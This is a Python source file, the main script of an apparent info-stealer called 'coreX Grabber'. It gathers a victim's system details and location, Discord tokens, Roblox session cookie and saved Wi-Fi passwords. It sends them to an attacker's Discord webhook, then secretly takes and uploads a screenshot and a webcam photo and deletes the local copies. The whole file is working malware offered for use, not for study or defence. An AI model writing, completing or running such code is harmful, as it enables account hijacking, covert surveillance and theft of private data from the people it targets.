#Note: Do not change any of this code or the grabber will not work. This grabber is brought to u by the project0xf dev team.

import os
import time
from datetime import datetime
from config import WEBHOOK_URL
from core_functions import get_system_info, take_screenshot, capture_webcam
from discord_grabber import get_discord_tokens_complete
from roblox_grabber import get_roblox_app_cookie
from wifi_grabber import get_wifi_passwords
from webhook_sender import send_to_webhook, send_embed

def main():
    print("coreX Grabber - Processing...")

    sys_info = get_system_info()
    tokens = get_discord_tokens_complete()
    roblox_data = get_roblox_app_cookie()
    wifi = get_wifi_passwords()

    fields = []
    sys_text = f"""Hostname: {sys_info['hostname']}
User: {sys_info['user']}
IP: {sys_info['ip']}
Location: {sys_info['location']}
OS: {sys_info['os']}
Admin: {sys_info['admin']}"""
    
    fields.append({'name': 'System Information', 'value': f'```\n{sys_text}\n```', 'inline': False})
    if tokens:
        token_text = '\n'.join(tokens[:10])
        if len(tokens) > 10:
            token_text += f'\n... and {len(tokens) - 10} more'
        fields.append({'name': f'Discord Tokens ({len(tokens)})', 'value': f'```\n{token_text}\n```', 'inline': False})
    else:
        fields.append({'name': 'Discord Tokens', 'value': '```\nNone found\n```', 'inline': False})
    if roblox_data:
        if isinstance(roblox_data, dict) and 'cookie' in roblox_data:
            roblox_text = f"User ID: {roblox_data.get('user_id', 'Unknown')}\nCookie: {roblox_data['cookie']}"
        else:
            roblox_text = str(roblox_data)
        fields.append({'name': 'Roblox Cookie', 'value': f'```\n{roblox_text}\n```', 'inline': False})
    else:
        fields.append({'name': 'Roblox Cookie', 'value': '```\nNot found\n```', 'inline': False})
    if wifi:
        wifi_text = '\n'.join([f"{w['ssid']}: {w['password']}" for w in wifi[:15]])
        if len(wifi) > 15:
            wifi_text += f'\n... and {len(wifi) - 15} more'
        fields.append({'name': f'Wi-Fi Networks ({len(wifi)})', 'value': f'```\n{wifi_text}\n```', 'inline': False})
    else:
        fields.append({'name': 'Wi-Fi Networks', 'value': '```\nNone found\n```', 'inline': False})
    send_embed('coreX grabber | @hecto.oooo', fields)
    screenshot = take_screenshot()
    if screenshot:
        send_to_webhook("**Screenshot**", screenshot)
        os.remove(screenshot)
    webcam = capture_webcam()
    if webcam:
        send_to_webhook("**Webcam**", webcam)
        os.remove(webcam)
    print("Done. Check Discord.")
if __name__ == "__main__":
    if not WEBHOOK_URL or WEBHOOK_URL == "YOUR_WEBHOOK_HERE":
        print("Set WEBHOOK_URL in config.py")
    else:
        main()